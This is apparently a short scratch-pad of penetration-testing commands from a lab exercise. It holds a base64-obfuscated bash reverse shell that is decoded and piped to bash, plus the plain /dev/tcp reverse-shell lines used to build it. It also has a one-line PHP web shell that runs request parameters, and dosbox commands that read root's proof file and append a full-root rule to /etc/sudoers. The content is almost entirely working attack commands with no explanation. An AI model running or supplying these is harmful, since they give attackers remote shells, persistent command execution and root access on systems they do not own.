wpscan 

echo YmFzaCAtaSAgPiYgL2Rldi90Y3AvMTkyLjE2OC40NS4yNDUvODAgMD4mMSAK | base64 -d | bash

echo -n "bash -i >& /dev/tcp/192.168.45.245/80 0>&1" | base64
echo "bash -i >& /dev/tcp/192.168.45.193/80 0>&1 " | base64
echo "bash -i  >& /dev/tcp/192.168.45.245/80 0>&1 " | base64

<?php system($_REQUEST['cmd']) ?>

netstat -ano | grep LISTEN

dosbox -c 'mount c /' -c 'type c:\root\proof.txt'

dosbox -c 'mount c /' -c "echo commander ALL=(ALL:ALL) ALL >> C:$LFILE" -c exit
dosbox -c 'mount c /' -c "echo commander ALL=(ALL:ALL) ALL >> c:\etc\sudoers" -c exit